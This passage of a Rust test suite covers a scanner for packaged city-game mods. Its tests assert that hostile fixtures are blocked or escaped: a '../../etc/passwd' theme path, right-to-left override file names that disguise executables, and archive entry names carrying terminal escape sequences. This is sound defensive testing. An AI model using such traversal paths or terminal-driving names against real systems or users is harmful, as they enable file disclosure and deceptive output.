    let deep = with_manifest(nested.as_bytes());
    assert_eq!(deep.verdict, Verdict::Blocked, "{:#?}", deep.findings);
}

#[test]
fn manifest_fields_are_strict() {
    let bidi =
        "id = \"demo\"\nname = \"Demo \u{202E}exe.png\"\nversion = \"1.0.0\"\napi = \"1.0\"\nkind = \"content\"\n";
    assert_review(&with_manifest(bidi.as_bytes()), "S007");
    let upper = manifest("WASM", "");
    assert_blocked(&with_manifest(upper.as_bytes()), "S003");
    let theme = manifest("content", "[ui]\ntheme = \"../../etc/passwd\"\n");
    assert_blocked(&with_manifest(theme.as_bytes()), "S008");
    let hash = manifest("wasm", &format!("[wasm]\nsha256 = \"{}\"\n", "AB".repeat(32)));
    let module = wasm_module(HOST_LOG, "");
    assert_blocked(&scan(&package(&[("mod.toml", hash.as_bytes()), ("mod.wasm", &module)])), "S005");
}

// --- No false positives -------------------------------------------------------------------------------------

#[test]
fn a_benign_content_mod_of_every_file_type_is_clean() {
    let png = b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR\0\0\0\x10\0\0\0\x10\x08\x06\0\0\0";
    let css = br#"@media (min-width: 800px) { .panel { width: 50%; } }
@font-face { font-family: "Avenue"; src: url("fonts/avenue.woff2") format("woff2"); }
.panel { background: url(icon.png) no-repeat, linear-gradient(#fff, #eee); color: rgb(10 20 30 / 50%); }
.panel::after { content: "\2192"; }"#;
    let svg = format!(
        r##"<?xml version="1.0"?>{SVG_OPEN}<defs><linearGradient id="g"><stop offset="0"/></linearGradient>
<path id="p" d="M0 0L10 10"/></defs><use xlink:href="#p"/><rect fill="url(#g)" width="4" height="4"/>
<style>.a {{ fill: #fff; }}</style><text>Avenue &amp; co</text></svg>"##
    );
    let html = br##"<!doctype html><html><head><meta charset="utf-8"><title>Panel</title>
<link rel="stylesheet" href="theme.css"></head><body><div class="panel"><img src="icon.png" alt="">
<a href="#top">Top</a><p>Plain &amp; simple</p></div></body></html>"##;
    let report = scan(&content_package(&[
        ("lots/road.dat", &dbpf_file()),
        ("ui/icon.png", png),
        ("ui/theme.css", css),
        ("ui/logo.svg", svg.as_bytes()),
        ("ui/panel.html", html),
        ("ui/data.json", br#"{"name": "Avenue", "values": [1, 2, 3]}"#),
        ("README.md", b"# Demo\n\nA plain readme.\n"),
    ]));
    assert_clean(&report);
}

#[test]
fn a_streamed_archive_with_data_descriptors_is_clean() {
    let mut writer = ZipWriter::new_stream(Vec::new());
    for (name, bytes) in [
        ("mod.toml", manifest("content", "").into_bytes()),
        ("ui/theme.css", b".panel { color: red; }".to_vec()),
        ("ui/panel.html", b"<p>hello</p>".to_vec()),
    ] {
        writer.start_file(name, deflated()).expect("entry starts");
        writer.write_all(&bytes).expect("entry written");
    }
    let bytes = writer.finish().expect("zip finishes").into_inner();
    assert_clean(&scan(&bytes));
}

#[test]
fn a_valid_minimal_wasm_mod_is_clean() {
    let module = wasm_module(HOST_LOG, "i32.const 0 i32.const 0 call $log");
    let report = scan(&wasm_package(&module));
    assert_clean(&report);
    assert!(report.wasm_summary.expect("summary").valid);
}

#[test]
fn mod_kinds_parse_in_lowercase_only() {
    assert_eq!(ModKind::parse("wasm"), Some(ModKind::Wasm));
    assert_eq!(ModKind::parse("WASM"), None);
    assert_eq!(ModKind::parse("native\0"), None);
}

// --- Report output ------------------------------------------------------------------------------------------

/// A package whose entry names would drive a terminal: a title change and screen clear, and a right-to-left
/// override that shows `exe.png` as `gnp.exe`.
fn terminal_attack_package() -> Vec<u8> {
    raw_content_package(&[
        RawEntry::stored("ui/\u{1b}]0;owned\u{7}\u{1b}[2J.css", b"a{}"),
        RawEntry::stored("ui/\u{202E}gnp.exe", b"x"),
        RawEntry::stored("ui/\u{9b}31mred.css", b"a{}"),
    ])
}

#[test]
fn the_json_report_escapes_hostile_names() {
    let report = scan(&terminal_attack_package());
    assert_blocked(&report, "Z006");
    let json = serde_json::to_string(&report).expect("JSON");
    assert!(!json.contains('\u{1b}') && !json.contains('\u{7}'), "{json}");
    let parsed: serde_json::Value = serde_json::from_str(&json).expect("round trip");
    assert_eq!(parsed["verdict"], "blocked");
}

/// Behaviour: in text mode a hostile entry name is printed escaped, never as the raw terminal-driving characters.
/// Why: a package must not be able to clear the screen or reorder the report the reviewer reads.
#[test]
fn the_text_report_prints_a_hostile_name_escaped() {
    let dir = temp_dir("cli-escape");
    let path = dir.join("escape.citymod");
    let package = raw_content_package(&[RawEntry::stored("\u{1b}[2J\u{202E}evil", b"x")]);
    std::fs::write(&path, package).expect("package written");
    let output = std::process::Command::new(env!("CARGO_BIN_EXE_avenue-scan")).arg(&path).output().expect("runs");
    let text = String::from_utf8(output.stdout).expect("UTF-8 report");
    assert!(!text.contains('\u{1b}') && !text.contains('\u{202E}'), "raw character in:\n{}", text.escape_debug());
    assert!(text.contains("\\u{1b}[2J\\u{202e}evil"), "the escaped name is shown:\n{text}");
    std::fs::remove_dir_all(&dir).expect("temp dir removed");
}

#[test]
fn the_text_report_cannot_drive_the_terminal() {
    let dir = temp_dir("cli");
    let path = dir.join("hostile.citymod");
    std::fs::write(&path, terminal_attack_package()).expect("package written");
    let output = std::process::Command::new(env!("CARGO_BIN_EXE_avenue-scan")).arg(&path).output().expect("runs");
    assert_eq!(output.status.code(), Some(3));
    let text = String::from_utf8(output.stdout).expect("UTF-8 report");
    for forbidden in ['\u{1b}', '\u{7}', '\u{9b}', '\u{202E}'] {
        assert!(!text.contains(forbidden), "raw {:?} in the report:\n{}", forbidden, text.escape_debug());
    }
    assert!(text.contains("Z006"), "{text}");
    std::fs::remove_dir_all(&dir).expect("temp dir removed");
}
